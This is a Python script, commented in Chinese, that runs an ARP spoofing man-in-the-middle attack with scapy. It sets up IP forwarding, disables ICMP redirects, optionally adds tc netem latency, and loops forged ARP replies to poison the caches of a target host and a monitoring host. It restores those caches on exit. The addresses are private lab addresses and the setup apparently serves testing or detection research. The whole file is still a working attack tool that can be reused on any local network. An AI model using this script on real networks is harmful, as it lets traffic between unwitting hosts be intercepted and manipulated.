import subprocess
import sys
import time
import scapy.all as scapy

# ================= 參數設定 =================
INTERFACE = "ens33"             # 攻擊機網卡名稱
TARGET_IP = "192.168.56.101"   # 受害者（目標機）IP
GATEWAY_IP = "192.168.56.100"  # 監控機（Kali）IP
EXTRA_DELAY_MS = 50             # 模擬多跳延遲（ms），0 表示不加 tc netem 延遲
# ============================================


def run_cmd(cmd):
    subprocess.run(cmd, check=False, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def setup_environment(interface, delay_ms=0):
    """前置作業：開啟 IP Forwarding、關閉 ICMP Redirect、視需求套用 tc netem 延遲"""
    run_cmd(["sysctl", "-w", "net.ipv4.ip_forward=1"])
    run_cmd(["sysctl", "-w", "net.ipv4.conf.all.send_redirects=0"])
    run_cmd(["sysctl", "-w", "net.ipv4.conf.default.send_redirects=0"])
    run_cmd(["sysctl", "-w", f"net.ipv4.conf.{interface}.send_redirects=0"])
    print("[+] 已開啟 IP Forwarding 並關閉 ICMP Redirect")

    if delay_ms > 0:
        run_cmd(["tc", "qdisc", "replace", "dev", interface, "root", "netem", "delay", f"{delay_ms}ms"])
        print(f"[+] 已在 {interface} 套用 tc netem 延遲: {delay_ms}ms")


def cleanup_environment(interface, delay_ms=0):
    """收尾作業：移除 tc netem 延遲規則"""
    if delay_ms > 0:
        run_cmd(["tc", "qdisc", "del", "dev", interface, "root"])
        print(f"[+] 已清除 {interface} 上的 tc netem 延遲規則")


def get_mac(ip):
    """獲取目標設備的 MAC 位址"""
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, iface=INTERFACE, timeout=3, verbose=False)[0]
    if not answered_list:
        raise RuntimeError(f"無法取得 {ip} 的 MAC 位址，請確認主機在線且網卡 {INTERFACE} 正確。")
    return answered_list[0][1].hwsrc


# 在 spoof() 裡面明確指定 src 和 hwsrc
def spoof(target_ip, target_mac, spoof_ip, attacker_mac):
    """執行欺騙（明確指定 Layer 2 src 與 ARP hwsrc，相容舊版核心）"""
    packet = scapy.Ether(src=attacker_mac, dst=target_mac) / scapy.ARP(
        op=2,
        hwsrc=attacker_mac,
        psrc=spoof_ip,
        hwdst=target_mac,
        pdst=target_ip,
    )
    scapy.sendp(packet, iface=INTERFACE, verbose=False)


def restore(destination_ip, destination_mac, source_ip, source_mac):
    """還原目標設備正常的 ARP 快取表"""
    packet = scapy.Ether(dst=destination_mac) / scapy.ARP(
        op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac
    )
    scapy.sendp(packet, iface=INTERFACE, count=3, verbose=False)


if __name__ == "__main__":
    # 支援直接從命令列傳入延遲 ms，例如: sudo python3 arp_spoof_test.py 5
    if len(sys.argv) >= 2:
        EXTRA_DELAY_MS = int(sys.argv[1])

    setup_environment(INTERFACE, EXTRA_DELAY_MS)

    print("[*] 正在解析目標與監控機 MAC 位址...")
    target_mac = get_mac(TARGET_IP)
    gateway_mac = get_mac(GATEWAY_IP)
    print(f"[+] {TARGET_IP} -> {target_mac}")
    print(f"[+] {GATEWAY_IP} -> {gateway_mac}")
    
    attacker_mac = scapy.get_if_hwaddr(INTERFACE)
    print(f"[+] Attacker ({INTERFACE}) -> {attacker_mac}")

    sent_packets_count = 0
    try:
        while True:
            spoof(TARGET_IP, target_mac, GATEWAY_IP, attacker_mac)
            spoof(GATEWAY_IP, gateway_mac, TARGET_IP, attacker_mac)
            sent_packets_count += 2
            print(f"\r[*] Packets Sent {sent_packets_count}", end="", flush=True)
            time.sleep(0.5)
    except KeyboardInterrupt:
        print("\n[!] Ctrl + C pressed... Exiting")
        restore(GATEWAY_IP, gateway_mac, TARGET_IP, target_mac)
        restore(TARGET_IP, target_mac, GATEWAY_IP, gateway_mac)
        cleanup_environment(INTERFACE, EXTRA_DELAY_MS)
        print("[+] Arp Spoof Stopped & Restored")
